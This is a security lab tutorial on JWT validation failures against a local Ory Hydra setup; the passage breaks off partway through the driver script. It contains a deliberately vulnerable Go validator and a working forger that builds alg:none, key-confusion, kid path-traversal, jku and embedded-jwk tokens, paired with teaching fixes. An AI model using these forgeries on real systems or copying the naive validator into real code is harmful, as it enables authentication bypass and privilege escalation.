#iam-ory #labs #hydra

# Lab 03 - Naive JWT validation and how it fails

> [!abstract] What you will learn
> - How a hand-written JSON Web Token (JWT) validator that "verifies the signature" still lets an attacker become admin, using only public information: the issuer's published keys and the header of one of her own tokens.
> - How to forge tokens with `alg: none`, RS256-to-HS256 key confusion, `kid` path traversal, a `jku` URL and an embedded `jwk`, and why each one works against the naive validator.
> - How to close the holes one fix at a time (algorithm allow-list, keys only from the issuer, required claims, audience, introspection), rerunning every token after each fix.
> - Why real, correctly signed tokens from Ory Hydra v26.2.0 (an expired one, one for another API, an ID token, a revoked one) are just as dangerous as forgeries when the claim checks are missing.
> - Why requiring `typ: at+jwt` (the rule from RFC 9068, the JWT profile for OAuth access tokens) rejects every Hydra v26.2.0 access token, and which claim separates Hydra's access tokens from its ID tokens instead.
> - How a resource server should answer a bad token on the wire (`401` with `WWW-Authenticate: Bearer error="invalid_token"`, `403` with `insufficient_scope`).

## Objective

Run a small reports API that accepts Hydra JWT access tokens, attack it until Mallory reads the admin endpoint, then fix the validator one group of checks at a time until every attack fails and only Asha's legitimate token works. Every token is run against every stage of the API, so you see exactly which fix stopped which attack and which attacks survive each fix.

This lab is the hands-on companion to [[13 - JWT Validation and Attacks]]. That chapter runs fourteen tokens from a toy issuer through a naive and a library-based validator. Here the issuer is a real Ory Hydra v26.2.0 (the open-source OAuth 2.0 and OpenID Connect server from Ory), the validator sits inside an API that answers real HTTP requests, and the fixes are switched on one by one so you can watch the attack surface shrink.

> [!danger] Only against your own servers
> Everything runs on `127.0.0.1`. Mallory's forgeries target your own API, and her key server is your own process. Never send forged tokens to a system you do not own.

> [!warning] Toy code
> The naive branch of the validator is deliberately broken, and even the fully fixed version is hand-written for teaching. In production use a maintained library with an explicit configuration (the chapter's `validate/main.go` shows one with `github.com/golang-jwt/jwt/v5`). Hydra runs in `--dev` mode with an in-memory database, and the script accepts login and consent through Hydra's admin API instead of showing a login page.

## Prerequisites

- [[Lab 00 - Environment Setup]]: Go 1.27, curl, openssl, jq, Python 3, and the Ory Hydra v26.2.0 binary built by `demos/build-ory.sh` (the script finds it through `${ORY_BIN:-../../bin}`). No containers and no Kubernetes.
- Reading: [[11 - JWT Anatomy]] (header, payload, signature), [[12 - JWT Algorithms, Keys and JWKS]] (RS256, HS256, key sets) and [[13 - JWT Validation and Attacks]] (the checklist). The "Reading the output" sections assume that vocabulary.
- Ports 23701 (the API), 23702 (Mallory's key server), 23710 and 23711 (Hydra public and admin) free on `127.0.0.1`.

All files are in `demos/06-labs/lab-03-naive-jwt/`.

## Architecture

```mermaid
flowchart LR
    subgraph Hydra["Ory Hydra v26.2.0 (auth.example.com role)"]
        Pub["Public port 23710: /oauth2/auth, /oauth2/token, /oauth2/revoke, /.well-known/jwks.json"]
        Adm["Admin port 23711: clients, login and consent accept, /admin/oauth2/introspect"]
    end
    subgraph API["Reports API 127.0.0.1:23701 (api.example.com role)"]
        V["validate(): naive branch plus -fix alg,keys,claims,aud,typ,introspect"]
        R["GET /reports (any valid token), GET /admin/users (scope admin)"]
    end
    subgraph M["Mallory"]
        F["mallory: forges tokens from Hydra's public JWKS"]
        J["Her JWKS on 127.0.0.1:23702"]
    end
    Pub -->|"JWKS fetched once at start-up"| V
    V -->|"introspection (fix 5 only)"| Adm
    F -->|"Authorization: Bearer forged token"| R
    V -.->|"naive branch follows jku"| J
```

There are two trust boundaries. Everything in a request to the API, including the whole token and its header, comes from the client, who may be Mallory. The API may trust only what it configured itself: Hydra's issuer URL, the key set it downloaded from Hydra (its JSON Web Key Set, JWKS), its own audience identifier (`https://api.example.com`), its algorithm allow-list and its clock. The naive branch breaks that rule in five places, and each fix restores one of them.

The tokens Asha gets come from a normal authorization code flow with Proof Key for Code Exchange (PKCE, RFC 7636: the client proves at the token endpoint that it started the flow):

```mermaid
sequenceDiagram
    participant S as run.sh (Asha's browser and the reports web app)
    participant H as Hydra public port
    participant A as Hydra admin port
    participant API as Reports API
    S->>H: GET /oauth2/auth?client_id=reports-web&scope=openid+reports.read&audience=https://api.example.com&code_challenge=...
    H-->>S: 302 to the login URL with login_challenge
    S->>A: PUT /admin/oauth2/auth/requests/login/accept {"subject":"asha"}
    S->>H: GET redirect_to (login_verifier)
    H-->>S: 302 to the consent URL with consent_challenge
    S->>A: PUT /admin/oauth2/auth/requests/consent/accept {grant_scope, grant_access_token_audience}
    S->>H: GET redirect_to (consent_verifier)
    H-->>S: 303 to https://app.example.com/callback?code=...
    S->>H: POST /oauth2/token (Basic auth, code, code_verifier)
    H-->>S: 200 {access_token (JWT), id_token (JWT), ...}
    S->>API: GET /reports Authorization: Bearer access_token
    Note over API: validate() with the fixes of this stage
    API-->>S: 200, 401 invalid_token or 403 insufficient_scope
```

[[03 - The Login and Consent Challenge Flow]] explains the challenge round trips; [[Lab 04 - OAuth Code Flow with PKCE by Hand]] walks the same flow by hand in a browser.

### The tokens

| # | Token | Sent to | Who made it | What it tests |
|---|---|---|---|---|
| 1 | Asha's access token | `GET /reports` | Hydra | The legitimate case: must be `200` at every stage |
| 2 | Asha's access token | `GET /admin/users` | Hydra | Scope check: Asha has `reports.read`, not `admin`, so `403` |
| 3 | Payload replaced, Asha's real signature kept | `GET /admin/users` | Mallory | Whether the signature is checked at all |
| 4 | `alg: none`, empty signature | `GET /admin/users` | Mallory | Whether the header can switch verification off |
| 5 | `alg: HS256`, HMAC keyed with Hydra's RSA public key | `GET /admin/users` | Mallory | Key confusion |
| 6 | `alg: HS256`, `kid: ../../…/dev/null`, HMAC with an empty key | `GET /admin/users` | Mallory | `kid` injection into a file path |
| 7 | `jku` pointing to Mallory's key set, signed with her key | `GET /admin/users` | Mallory | Whether the token can choose where its key comes from |
| 8 | Mallory's public key embedded in the `jwk` header | `GET /admin/users` | Mallory | Whether the token can carry its own key |
| 9 | Asha's token from a client whose access tokens live 1 second | `GET /reports` | Hydra | `exp` |
| 10 | Asha's token for `https://billing.example.com` | `GET /reports` | Hydra | `aud`: a token for another API |
| 11 | Asha's ID token | `GET /reports` | Hydra | `aud`: an ID token used as an access token |
| 12 | Asha's token, revoked at Hydra | `GET /reports` | Hydra | Revocation |

Mallory's forged payload claims `sub: mallory`, `scp: ["admin"]`, Hydra's issuer, the API's audience and a fresh `exp`: everything a careful validator would check, except that she cannot produce Hydra's signature. Tokens 9 to 12 are the opposite: perfectly signed by Hydra, wrong in what they say or in where they are used.

### The stages

| Stage | `-fix` | What the validator adds | Source of the rule |
|---|---|---|---|
| naive | (none) | Dispatches on the header's `alg`; finds the key through `jku`, then `jwk`, then the file `keys/<kid>`; checks scope; no claim checks | Every rule below, broken |
| +alg | `alg` | Only `RS256` is accepted, and a key is used only with the algorithm it is published for | RFC 8725 §3.1 |
| +keys | `alg,keys` | Keys only from Hydra's JWKS, fetched at start-up, selected by `kid`; `jku` and `jwk` ignored | RFC 8725 §3.10, RFC 9068 §4 |
| +claims | `alg,keys,claims` | `iss` exactly Hydra's issuer; `exp` required, with 30 s leeway; `nbf` and `iat` not in the future; `sub` present | RFC 7519 §4.1, RFC 9068 §4 |
| +aud | `alg,keys,claims,aud` | `aud` must contain `https://api.example.com` | RFC 8725 §3.9, RFC 9068 §4 |
| +introspect | `alg,keys,claims,aud,introspect` | Asks Hydra's introspection endpoint whether the token is still active | RFC 7662 (OAuth token introspection) |
| +aud +typ | `alg,keys,claims,aud,typ` | Requires `typ: at+jwt` (shown to demonstrate the trap, not to keep) | RFC 9068 §4 |

The rule behind the first two fixes, quoted from the JWT Best Current Practices: "Libraries MUST enable the caller to specify a supported set of algorithms and MUST NOT use any other algorithms when performing cryptographic operations. The library MUST ensure that the "alg" or "enc" header specifies the same algorithm that is used for the cryptographic operation. Moreover, each key MUST be used with exactly one algorithm, and this MUST be checked when the cryptographic operation is performed" ([RFC 8725 §3.1](https://www.rfc-editor.org/rfc/rfc8725#section-3.1)). On `jku` and `x5u`, the same document warns that "blindly following a "jku" (JWK set URL) or "x5u" (X.509 URL) header, which may contain an arbitrary URL, could result in server-side request forgery (SSRF) attacks" ([RFC 8725 §3.10](https://www.rfc-editor.org/rfc/rfc8725#section-3.10)). [[13 - JWT Validation and Attacks]] quotes the rest of the checklist, including RFC 9068 §4's access-token rules.

## Step 1: start Hydra and read its configuration

`hydra.yml`:

```yaml
dsn: memory
serve:
  public:
    host: 127.0.0.1
    port: 23710
  admin:
    host: 127.0.0.1
    port: 23711
urls:
  self:
    issuer: http://127.0.0.1:23710/
  login: http://127.0.0.1:23719/login
  consent: http://127.0.0.1:23719/consent
strategies:
  access_token: jwt
secrets:
  system:
    - lab03-demo-secret-not-for-production
```

- `dsn: memory` keeps everything in an in-memory SQLite database, so every run starts empty.
- `strategies.access_token: jwt` makes Hydra issue access tokens as signed JWTs instead of its default opaque `ory_at_…` strings. Only JWTs can be validated locally, which is what this lab is about ([[06 - Hydra Tokens - Opaque, JWT, Introspection and Revocation]]).
- `urls.login` and `urls.consent` point at a port nothing listens on. The script never visits them: it reads the `login_challenge` and `consent_challenge` from the redirect and accepts them through the admin API, which is what a login app would do after checking a password.
- The issuer is `http://127.0.0.1:23710/`, with the trailing slash. Hydra puts exactly this string in `iss`, so the API's expected issuer must match it character for character.

`run.sh` registers two confidential clients through `POST /admin/clients`. Both may request the audiences `https://api.example.com` and `https://billing.example.com`; the second, `reports-short`, sets `authorization_code_grant_access_token_lifespan` to `1s` so you get a real Hydra token that expires almost at once. That per-client field is defined in Hydra's `client/client.go` (`AuthorizationCodeGrantAccessTokenLifespan`) and overrides the global `ttl.access_token` for tokens from the authorization code grant.

## Step 2: read the naive API

`api/main.go` (Go 1.27.4, standard library only):

```go
// Lab 03: a reports API that validates Hydra JWT access tokens.
// It starts deliberately naive; each -fix turns on one group of checks.
package main

import (
	"crypto"
	"crypto/hmac"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"errors"
	"flag"
	"fmt"
	"log"
	"math/big"
	"net/http"
	"net/url"
	"os"
	"slices"
	"strings"
	"time"
)

var (
	addr     = flag.String("addr", "127.0.0.1:23701", "listen address")
	issuer   = flag.String("issuer", "http://127.0.0.1:23710/", "trusted issuer")
	adminURL = flag.String("hydra-admin", "http://127.0.0.1:23711", "Hydra admin URL (introspection)")
	audience = flag.String("audience", "https://api.example.com", "this API's identifier")
	fixList  = flag.String("fix", "", "comma-separated fixes: alg,keys,claims,aud,typ,introspect")
	leeway   = 30 * time.Second
	enc      = base64.RawURLEncoding
	logger   = log.New(os.Stdout, "[api] ", 0)
	fix      = map[string]bool{}
	trusted  = map[string]jwk{} // kid -> key, from the issuer's JWKS at startup
	errScope = errors.New("insufficient_scope")
)

type jwk struct {
	Kty, Kid, Alg, Use, N, E string
}

type header struct {
	Alg, Kid, Typ, Jku string
	Jwk                *jwk
}

type claims struct {
	Iss, Sub      string
	Aud           any
	Exp, Nbf, Iat *int64
	Scp           []string
}

func (k jwk) rsa() *rsa.PublicKey {
	n, _ := enc.DecodeString(k.N)
	e, _ := enc.DecodeString(k.E)
	return &rsa.PublicKey{N: new(big.Int).SetBytes(n), E: int(new(big.Int).SetBytes(e).Int64())}
}

func pemOf(k jwk) []byte {
	der, _ := x509.MarshalPKIXPublicKey(k.rsa())
	return pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: der})
}

func getJSON(u string, v any) error {
	resp, err := http.Get(u)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	return json.NewDecoder(resp.Body).Decode(v)
}

// loadKeys fetches the issuer's JWKS once and caches every key as keys/<kid> (PEM) for the naive lookup.
func loadKeys() {
	var set struct{ Keys []jwk }
	if err := getJSON(strings.TrimSuffix(*issuer, "/")+"/.well-known/jwks.json", &set); err != nil {
		log.Fatal(err)
	}
	os.MkdirAll("keys", 0o755)
	for _, k := range set.Keys {
		trusted[k.Kid] = k
		os.WriteFile("keys/"+k.Kid, pemOf(k), 0o644)
	}
}

func audList(a any) []string {
	switch v := a.(type) {
	case string:
		return []string{v}
	case []any:
		var out []string
		for _, x := range v {
			s, _ := x.(string)
			out = append(out, s)
		}
		return out
	}
	return nil
}

func validate(tok string) (*claims, error) {
	p := strings.Split(tok, ".")
	if len(p) != 3 {
		return nil, errors.New("malformed token")
	}
	var h header
	var c claims
	hb, err1 := enc.DecodeString(p[0])
	cb, err2 := enc.DecodeString(p[1])
	sig, err3 := enc.DecodeString(p[2])
	if err1 != nil || err2 != nil || err3 != nil || json.Unmarshal(hb, &h) != nil || json.Unmarshal(cb, &c) != nil {
		return nil, errors.New("malformed token")
	}
	signed := []byte(p[0] + "." + p[1])

	// FIX typ: RFC 9068 access tokens carry typ at+jwt. Hydra v26.2.0 sends "JWT", so this breaks Hydra.
	if fix["typ"] && h.Typ != "at+jwt" && h.Typ != "application/at+jwt" {
		return nil, fmt.Errorf("typ %q is not at+jwt", h.Typ)
	}
	// FIX alg: our allow-list decides, never the header.
	if fix["alg"] && h.Alg != "RS256" {
		return nil, fmt.Errorf("alg %q not allowed", h.Alg)
	}

	// Find the key.
	var pub *rsa.PublicKey
	var secret []byte
	if fix["keys"] {
		// FIX keys: only keys we fetched from the issuer ourselves, selected by kid; jku and jwk are ignored.
		k, ok := trusted[h.Kid]
		if !ok {
			return nil, fmt.Errorf("unknown kid %q", h.Kid)
		}
		if fix["alg"] && k.Alg != h.Alg {
			return nil, fmt.Errorf("key %q is for %s, not %s", h.Kid, k.Alg, h.Alg)
		}
		pub = k.rsa()
	} else {
		// NAIVE: the token tells us where its key is.
		switch {
		case h.Jku != "":
			var set struct{ Keys []jwk }
			if err := getJSON(h.Jku, &set); err != nil {
				return nil, err
			}
			for _, k := range set.Keys {
				if k.Kid == h.Kid {
					pub = k.rsa()
				}
			}
		case h.Jwk != nil:
			pub = h.Jwk.rsa()
		default:
			b, err := os.ReadFile("keys/" + h.Kid)
			if err != nil && h.Alg != "none" {
				return nil, fmt.Errorf("no key for kid %q", h.Kid)
			}
			secret = b
			if blk, _ := pem.Decode(b); blk != nil {
				if k, err := x509.ParsePKIXPublicKey(blk.Bytes); err == nil {
					pub, _ = k.(*rsa.PublicKey)
				}
			}
		}
	}

	// Verify the signature with the algorithm the header names (NAIVE dispatch; FIX alg already pinned it).
	switch h.Alg {
	case "none":
		// NAIVE: an unsecured JWT has nothing to verify.
	case "HS256":
		m := hmac.New(sha256.New, secret)
		m.Write(signed)
		if !hmac.Equal(sig, m.Sum(nil)) {
			return nil, errors.New("bad HMAC")
		}
	case "RS256":
		d := sha256.Sum256(signed)
		if pub == nil || rsa.VerifyPKCS1v15(pub, crypto.SHA256, d[:], sig) != nil {
			return nil, errors.New("bad RSA signature")
		}
	default:
		return nil, fmt.Errorf("unsupported alg %q", h.Alg)
	}

	now := time.Now()
	// FIX claims: issuer, and time claims that must be present, not only checked when present.
	if fix["claims"] {
		switch {
		case c.Iss != *issuer:
			return nil, fmt.Errorf("iss %q is not %q", c.Iss, *issuer)
		case c.Exp == nil:
			return nil, errors.New("exp missing")
		case now.After(time.Unix(*c.Exp, 0).Add(leeway)):
			return nil, fmt.Errorf("expired %s ago", now.Sub(time.Unix(*c.Exp, 0)).Round(time.Second))
		case c.Nbf != nil && now.Add(leeway).Before(time.Unix(*c.Nbf, 0)):
			return nil, errors.New("not valid yet (nbf)")
		case c.Iat != nil && now.Add(leeway).Before(time.Unix(*c.Iat, 0)):
			return nil, errors.New("issued in the future (iat)")
		case c.Sub == "":
			return nil, errors.New("sub missing")
		}
	}
	// FIX aud: the token must be meant for this API.
	if fix["aud"] && !slices.Contains(audList(c.Aud), *audience) {
		return nil, fmt.Errorf("aud %v does not contain %s", audList(c.Aud), *audience)
	}
	// FIX introspect: ask the issuer whether the token is still active (catches revocation).
	if fix["introspect"] {
		resp, err := http.PostForm(*adminURL+"/admin/oauth2/introspect", url.Values{"token": {tok}})
		if err != nil {
			return nil, err
		}
		var ir struct{ Active bool }
		json.NewDecoder(resp.Body).Decode(&ir)
		resp.Body.Close()
		if !ir.Active {
			return nil, errors.New("introspection: active=false")
		}
	}
	return &c, nil
}

func bearer(w http.ResponseWriter, r *http.Request, scope string) *claims {
	tok, ok := strings.CutPrefix(r.Header.Get("Authorization"), "Bearer ")
	if !ok {
		w.Header().Set("WWW-Authenticate", `Bearer realm="reports"`)
		http.Error(w, "missing bearer token", http.StatusUnauthorized)
		logger.Printf("%s %-12s -> 401 no token", r.Method, r.URL.Path)
		return nil
	}
	c, err := validate(tok)
	if err == nil && scope != "" && !slices.Contains(c.Scp, scope) {
		err = errScope
	}
	if err != nil {
		status, code := http.StatusUnauthorized, "invalid_token"
		if err == errScope {
			status, code = http.StatusForbidden, "insufficient_scope"
		}
		desc := strings.ReplaceAll(err.Error(), `"`, "'")
		w.Header().Set("WWW-Authenticate", fmt.Sprintf(`Bearer realm="reports", error="%s", error_description="%s"`, code, desc))
		if code == "insufficient_scope" {
			w.Header().Set("WWW-Authenticate", fmt.Sprintf(`Bearer realm="reports", error="%s", scope="%s"`, code, scope))
		}
		http.Error(w, code, status)
		logger.Printf("%s %-12s -> %d %s", r.Method, r.URL.Path, status, err)
		return nil
	}
	logger.Printf("%s %-12s -> 200 sub=%s scp=%v aud=%v", r.Method, r.URL.Path, c.Sub, c.Scp, audList(c.Aud))
	return c
}

func main() {
	flag.Parse()
	for _, f := range strings.Split(*fixList, ",") {
		if f != "" {
			fix[f] = true
		}
	}
	loadKeys()
	mux := http.NewServeMux()
	mux.HandleFunc("GET /reports", func(w http.ResponseWriter, r *http.Request) {
		if c := bearer(w, r, ""); c != nil {
			w.Header().Set("Content-Type", "application/json")
			json.NewEncoder(w).Encode(map[string]any{"reports": []string{"q3-sales.pdf"}, "for": c.Sub})
		}
	})
	mux.HandleFunc("GET /admin/users", func(w http.ResponseWriter, r *http.Request) {
		if c := bearer(w, r, "admin"); c != nil {
			w.Header().Set("Content-Type", "application/json")
			json.NewEncoder(w).Encode(map[string]any{"users": []string{"asha", "ravi"}, "for": c.Sub})
		}
	})
	logger.Printf("listening on %s fixes=[%s] trusted kids=%d", *addr, *fixList, len(trusted))
	log.Fatal((&http.Server{Addr: *addr, Handler: mux, ReadHeaderTimeout: 5 * time.Second}).ListenAndServe())
}
```

Read `validate` from top to bottom with all fixes off, and find the five places where the token decides how it is checked:

1. **The key lookup** (`// NAIVE: the token tells us where its key is`). If the header has `jku`, the API downloads a key set from that URL. If it has `jwk`, the API uses the key inside the token. Otherwise it reads the file `keys/` + `kid`, a cache of Hydra's keys written at start-up. Each branch lets the token choose its own key, and the file branch also lets the token choose a path.
2. **The algorithm switch.** `case "none"` verifies nothing. `case "HS256"` computes an HMAC (a hash keyed with a shared secret) with whatever bytes the key file held, which for a real `kid` is Hydra's RSA *public* key in PEM form.
3. **No claim checks.** After the signature, the naive branch looks at nothing except `scp` for the admin endpoint. No `iss`, no `exp`, no `aud`.
4. **No revocation.** Nothing asks Hydra whether the token is still active.
5. **The scope check is fine.** `bearer` refuses a valid token without the required scope with `403 insufficient_scope`. It never helps against forgeries, because Mallory writes `scp: ["admin"]` herself.

Then read each `// FIX` block and predict which of the twelve tokens it will stop before you run anything. Write your predictions down; the matrix in step 4 grades them.

`bearer` answers failures the way RFC 6750 (bearer token usage) describes. For `invalid_token`: "The access token provided is expired, revoked, malformed, or invalid for other reasons. The resource SHOULD respond with the HTTP 401 (Unauthorized) status code." For `insufficient_scope`: "The resource server SHOULD respond with the HTTP 403 (Forbidden) status code and MAY include the "scope" attribute with the scope necessary to access the protected resource." And for a request with no token at all, the server "SHOULD NOT include an error code or other error information" ([RFC 6750 §3.1](https://www.rfc-editor.org/rfc/rfc6750#section-3.1)). The `error_description` this toy puts in the header is a debugging aid; in production keep it vague, because it tells Mallory which check stopped her.

## Step 3: read Mallory's forger

`mallory/main.go`:

```go
// Lab 03: Mallory forges tokens using only public information (Hydra's JWKS and one of her own tokens).
// Usage: mallory <hydra issuer URL> <a real access token> <output file>; then serves her JWKS until killed.
package main

import (
	"crypto"
	"crypto/hmac"
	"crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"log"
	"math/big"
	"net/http"
	"os"
	"strings"
	"time"
)

var enc = base64.RawURLEncoding

type jwk struct{ Kty, Kid, Alg, Use, N, E string }

func seg(v any) string { b, _ := json.Marshal(v); return enc.EncodeToString(b) }

func hs256(key []byte, in string) string {
	m := hmac.New(sha256.New, key)
	m.Write([]byte(in))
	return enc.EncodeToString(m.Sum(nil))
}

func rs256(k *rsa.PrivateKey, in string) string {
	d := sha256.Sum256([]byte(in))
	s, _ := rsa.SignPKCS1v15(rand.Reader, k, crypto.SHA256, d[:])
	return enc.EncodeToString(s)
}

func pubJWK(p *rsa.PublicKey, kid string) map[string]string {
	return map[string]string{"kty": "RSA", "use": "sig", "alg": "RS256", "kid": kid,
		"n": enc.EncodeToString(p.N.Bytes()), "e": enc.EncodeToString(big.NewInt(int64(p.E)).Bytes())}
}

func main() {
	iss, real, out := os.Args[1], os.Args[2], os.Args[3]
	resp, err := http.Get(strings.TrimSuffix(iss, "/") + "/.well-known/jwks.json")
	if err != nil {
		log.Fatal(err)
	}
	var set struct{ Keys []jwk }
	json.NewDecoder(resp.Body).Decode(&set)
	resp.Body.Close()

	// The kid of the key that signed the real access token, and that key's public PEM.
	var rh struct{ Kid string }
	hb, _ := enc.DecodeString(strings.Split(real, ".")[0])
	json.Unmarshal(hb, &rh)
	var victimPEM []byte
	for _, k := range set.Keys {
		if k.Kid == rh.Kid {
			n, _ := enc.DecodeString(k.N)
			e, _ := enc.DecodeString(k.E)
			der, _ := x509.MarshalPKIXPublicKey(&rsa.PublicKey{N: new(big.Int).SetBytes(n), E: int(new(big.Int).SetBytes(e).Int64())})
			victimPEM = pem.EncodeToMemory(&pem.Block{Type: "PUBLIC KEY", Bytes: der})
		}
	}

	mine, _ := rsa.GenerateKey(rand.Reader, 2048)
	now := time.Now().Unix()
	evil := seg(map[string]any{"iss": iss, "sub": "mallory", "aud": []string{"https://api.example.com"},
		"scp": []string{"admin"}, "iat": now, "nbf": now, "exp": now + 300, "jti": "forged-by-mallory"})
	forge := func(h map[string]any, sign func(string) string) string {
		in := seg(h) + "." + evil
		return in + "." + sign(in)
	}
	rp := strings.Split(real, ".")
	tokens := []struct{ Name, Token string }{
		{"tampered payload, real signature", rp[0] + "." + evil + "." + rp[2]},
		{"alg none", forge(map[string]any{"alg": "none", "typ": "JWT"}, func(string) string { return "" })},
		{"HS256 keyed with Hydra public key", forge(map[string]any{"alg": "HS256", "typ": "JWT", "kid": rh.Kid},
			func(in string) string { return hs256(victimPEM, in) })},
		{"kid ../../dev/null, HS256 empty key", forge(map[string]any{"alg": "HS256", "typ": "JWT", "kid": "../../../../../../../../../../../../../../../../dev/null"},
			func(in string) string { return hs256(nil, in) })},
		{"jku to Mallory's JWKS", forge(map[string]any{"alg": "RS256", "typ": "JWT", "kid": rh.Kid, "jku": "http://127.0.0.1:23702/jwks.json"},
			func(in string) string { return rs256(mine, in) })},
		{"embedded jwk header", forge(map[string]any{"alg": "RS256", "typ": "JWT", "kid": rh.Kid, "jwk": pubJWK(&mine.PublicKey, rh.Kid)},
			func(in string) string { return rs256(mine, in) })},
	}
	f, _ := os.Create(out)
	json.NewEncoder(f).Encode(tokens)
	f.Close()
	for _, t := range tokens {
		h, _ := enc.DecodeString(strings.Split(t.Token, ".")[0])
		hs := string(h)
		if len(hs) > 110 {
			hs = hs[:110] + "..."
		}
		log.Printf("%-36s header=%s", t.Name, hs)
	}
	http.HandleFunc("GET /jwks.json", func(w http.ResponseWriter, r *http.Request) {
		log.Printf("JWKS fetched from %s by %s", r.RemoteAddr[:strings.LastIndex(r.RemoteAddr, ":")], r.UserAgent())
		json.NewEncoder(w).Encode(map[string]any{"keys": []any{pubJWK(&mine.PublicKey, rh.Kid)}})
	})
	log.Fatal(http.ListenAndServe("127.0.0.1:23702", nil))
}
```

Mallory uses only what any client can see: Hydra's public JWKS and the header of a real token (here Asha's, but her own would do, because she only needs the `kid`). Note what she does *not* have: Hydra's private key, the client secret, or access to the API's disk. Every forgery is built from the same payload; only the header and the signature differ:

- **Tampered payload:** Asha's header and signature with Mallory's payload. Tests whether the signature is checked at all.
- **`alg: none`:** an empty signature.
- **HS256 keyed with Hydra's public key:** she rebuilds the PEM encoding (the base64 text format between `-----BEGIN PUBLIC KEY-----` lines) of Hydra's RSA public key from the JWKS, byte for byte as the API's key cache stores it, and uses it as an HMAC secret.
- **`kid` path traversal:** a `kid` that walks out of `keys/` to `/dev/null`, an empty file, and an HMAC with an empty key.
- **`jku`:** her own key set on `127.0.0.1:23702`, containing her key under Hydra's `kid`, and a signature with her private key.
- **Embedded `jwk`:** the same key, carried in the header.

## Step 4: run every token against every stage

`run.sh` starts Hydra, gets the real tokens, starts Mallory, waits until the 1-second token is safely past its expiry plus the API's 30-second leeway, and then starts the API once per stage and sends all twelve requests:

```bash
#!/usr/bin/env bash
# Lab 03: real Hydra tokens and Mallory's forgeries against a reports API, one fix at a time.
set -u
cd "$(dirname "$0")"
HYDRA=${ORY_BIN:-../../bin}/hydra
[ -x "$HYDRA" ] || { echo "Hydra not found at $HYDRA: run ../../build-ory.sh or set ORY_BIN"; exit 1; }
PUB=http://127.0.0.1:23710 ADM=http://127.0.0.1:23711 API=http://127.0.0.1:23701
CB=https://app.example.com/callback
go build -o bin/ ./api ./mallory || exit 1
rm -rf keys tokens.json tmp.* hydra.log api.log mallory.log

HPID= APID= MPID=
cleanup() { kill $HPID $APID $MPID 2>/dev/null; wait 2>/dev/null; rm -rf tmp.* keys tokens.json tokens.env; }
trap cleanup EXIT
$HYDRA serve all --dev --sqa-opt-out -c hydra.yml > hydra.log 2>&1 & HPID=$!
for _ in $(seq 50); do curl -sf $PUB/health/ready >/dev/null && break; sleep 0.2; done

j() { python3 -c "import sys,json; d=json.load(sys.stdin); print($1)"; }
loc() { curl -s -o /dev/null -w '%{redirect_url}' "$@"; }
qp() { python3 -c 'import sys,urllib.parse as u; print(u.parse_qs(u.urlsplit(sys.argv[1]).query)[sys.argv[2]][0])' "$1" "$2"; }
b64json() { python3 -c 'import sys,base64,json; s=sys.argv[1]; print(json.dumps(json.loads(base64.urlsafe_b64decode(s+"="*(-len(s)%4)))))' "$1"; }

client() { # id lifespan-json-fragment
  curl -s -X POST $ADM/admin/clients -H 'Content-Type: application/json' -d '{"client_id":"'$1'","client_secret":"lab03-secret-'$1'",
    "grant_types":["authorization_code"],"response_types":["code"],"scope":"openid reports.read","redirect_uris":["'$CB'"],
    "audience":["https://api.example.com","https://billing.example.com"]'"${2:-}"'}' > /dev/null
}
# login CLIENT AUDIENCE: Asha logs in (login and consent accepted through the admin API), prints the token response
login() {
  local jar=tmp.jar.$RANDOM v c l r
  v=$(python3 -c 'import secrets;print(secrets.token_urlsafe(32))')
  c=$(printf %s "$v" | openssl dgst -sha256 -binary | basenc --base64url | tr -d '=')
  l=$(loc -c $jar -b $jar "$PUB/oauth2/auth?client_id=$1&response_type=code&scope=openid+reports.read&state=state-$RANDOM-lab03&nonce=nonce-$RANDOM-lab03&redirect_uri=$CB&audience=$(printf %s "$2" | jq -sRr @uri)&code_challenge=$c&code_challenge_method=S256")
  r=$(curl -s -X PUT "$ADM/admin/oauth2/auth/requests/login/accept?login_challenge=$(qp "$l" login_challenge)" -d '{"subject":"asha"}' | j 'd["redirect_to"]')
  l=$(loc -c $jar -b $jar "$r")
  r=$(curl -s -X PUT "$ADM/admin/oauth2/auth/requests/consent/accept?consent_challenge=$(qp "$l" consent_challenge)" \
    -d '{"grant_scope":["openid","reports.read"],"grant_access_token_audience":["'"$2"'"]}' | j 'd["redirect_to"]')
  l=$(loc -c $jar -b $jar "$r")
  curl -s -u "$1:lab03-secret-$1" -d grant_type=authorization_code -d "code=$(qp "$l" code)" -d redirect_uri=$CB -d code_verifier=$v $PUB/oauth2/token
  rm -f $jar
}

echo "Hydra $($HYDRA version | sed -n 's/^Version: *//p'), $(go version | cut -d' ' -f3), curl $(curl --version | head -1 | cut -d' ' -f2)"
echo
echo "== 1. Asha logs in to the reports web app; Hydra issues a JWT access token and an ID token"
client reports-web
client reports-short ',"authorization_code_grant_access_token_lifespan":"1s"'
R=$(login reports-web https://api.example.com)
AT=$(echo "$R" | j 'd["access_token"]'); IDT=$(echo "$R" | j 'd["id_token"]')
short() { sed -E 's/"(kid|jti|sid|at_hash)": "[^"]*"/"\1": "…"/g'; }
echo "access token header:  $(b64json "$(echo "$AT" | cut -d. -f1)" | short)"
echo "access token payload: $(b64json "$(echo "$AT" | cut -d. -f2)" | python3 -c 'import sys,json; d=json.load(sys.stdin); [d.pop(k) for k in ("iat","nbf","exp","ext") if k in d]; print(json.dumps(d))' | short)"
echo "ID token header:      $(b64json "$(echo "$IDT" | cut -d. -f1)" | short)"
echo "ID token payload:     $(b64json "$(echo "$IDT" | cut -d. -f2)" | python3 -c 'import sys,json; d=json.load(sys.stdin); [d.pop(k) for k in ("iat","rat","exp","auth_time") if k in d]; print(json.dumps(d))' | short)"
echo "JWKS at $PUB/.well-known/jwks.json: $(curl -s $PUB/.well-known/jwks.json | j '", ".join(k["kty"]+"/"+k["alg"]+"/"+k["use"] for k in d["keys"])')"

echo
echo "== 2. More real tokens: one for another API, one that expires after 1 s, one revoked at Hydra"
BILL=$(login reports-web https://billing.example.com | j 'd["access_token"]')
echo "billing token aud: $(b64json "$(echo "$BILL" | cut -d. -f2)" | j 'd["aud"]')"
SHORT=$(login reports-short https://api.example.com | j 'd["access_token"]'); T_SHORT=$(date +%s)
